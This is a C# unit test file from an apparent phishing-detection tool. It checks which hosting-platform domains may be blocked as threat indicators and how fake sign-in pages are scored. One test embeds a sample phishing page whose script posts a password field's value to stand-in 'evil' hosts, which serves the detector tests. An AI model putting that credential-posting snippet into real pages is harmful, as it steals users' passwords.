using Microsoft.Extensions.Options;
using NineLives.Core.Configuration;
using NineLives.Core.Models;
using NineLives.Core.Services;
using Xunit;

namespace NineLives.Tests;

/// <summary>
/// A platform that many use must not be blocked, but its name says nothing about the page that one customer has put there.
/// </summary>
public sealed class SharedPlatformTests
{
    private const string Password = "<input type='password' name='p'>";

    private static readonly IndicatorPolicy Policy = new(new SsrfGuard(), Options.Create(new DefenderOptions()), Options.Create(new SentinelOptions()));

    [Theory]
    [InlineData("evil-login.pages.dev")]
    [InlineData("a.evil-login.workers.dev")]
    [InlineData("evil-login.github.io")]
    [InlineData("evil-login.azurewebsites.net")]
    [InlineData("evil-login.azurefd.net")]
    [InlineData("evil.blob.core.windows.net")]
    [InlineData("evil.z13.web.core.windows.net")]
    [InlineData("evil.s3.amazonaws.com")]
    [InlineData("evil.s3.dualstack.eu-west-1.amazonaws.com")]
    [InlineData("evil.s3-website-us-east-1.amazonaws.com")]
    [InlineData("d111111abcdef8.cloudfront.net")]
    [InlineData("evil.onmicrosoft.com")]
    [InlineData("evil.zendesk.com")]
    public void SiteOfOneCustomer_CanBeBlocked(string host)
    {
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Domain, host, host)));
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/", host)));
    }

    [Theory]
    [InlineData("pages.dev")]
    [InlineData("github.io")]
    [InlineData("onmicrosoft.com")]
    [InlineData("zendesk.com")]
    [InlineData("wd3.myworkday.com")]
    [InlineData("contoso.sharepoint.com")]
    [InlineData("blob.core.windows.net")]
    [InlineData("z13.web.core.windows.net")]
    [InlineData("s3.amazonaws.com")]
    [InlineData("s3.eu-west-1.amazonaws.com")]
    [InlineData("storage.googleapis.com")]
    [InlineData("raw.githubusercontent.com")]
    [InlineData("login.microsoftonline.com")]
    public void WholePlatform_IsNotBlocked(string host)
    {
        Assert.NotNull(Policy.GetRefusal(new ExtractedIoc(IocType.Domain, host, host)));
        Assert.NotNull(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/", host)));
        Assert.Null(Policy.GetRefusal(new ExtractedIoc(IocType.Url, $"https://{host}/evil/login.html", host)));
    }

    /// <summary>Most phishing pages are at a hoster, so its good name must not speak for them.</summary>
    [Theory]
    [InlineData("evil-login.pages.dev")]
    [InlineData("evil.z13.web.core.windows.net")]
    [InlineData("evil-login.azurewebsites.net")]
    [InlineData("evil.eastus.cloudapp.azure.com")]
    [InlineData("s3.eu-west-1.amazonaws.com")]
    [InlineData("d111111abcdef8.cloudfront.net")]
    [InlineData("storage.googleapis.com")]
    [InlineData("script.google.com")]
    [InlineData("evil.global.ssl.fastly.net")]
    [InlineData("sign-in.example.net")]
    public void PageAtAHoster_IsJudgedLikeAnyOther(string host)
    {
        Assert.True(PageInspector.Inspect($"<title>Sign in to your account</title>Microsoft {Password}", new Uri($"https://{host}/a/")).Score >= 60);
        Assert.Equal(25, PageInspector.Inspect($"<form action='https://{host}/a'>{Password}</form>", new Uri("https://garden.example/")).Score);
        Assert.Equal(ThreatVerdict.Suspicious, new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.html", System.Text.Encoding.ASCII.GetBytes($"<html>{Password}<script>fetch('https://{host}/a', {{ body: p.value }})</script></html>")).Verdict);
    }

    [Theory]
    [InlineData("login.microsoftonline.com")]
    [InlineData("login.windows.net")]
    [InlineData("contoso.okta.com")]
    [InlineData("accounts.google.com")]
    public void SignInOfAKnownProvider_IsNoPhishing(string host)
    {
        Assert.Equal(0, PageInspector.Inspect($"<title>Sign in to your account</title>Microsoft {Password}", new Uri($"https://{host}/a/")).Score);
        Assert.Equal(0, PageInspector.Inspect($"<form action='https://{host}/a'>{Password}</form>", new Uri("https://garden.example/")).Score);
    }
}
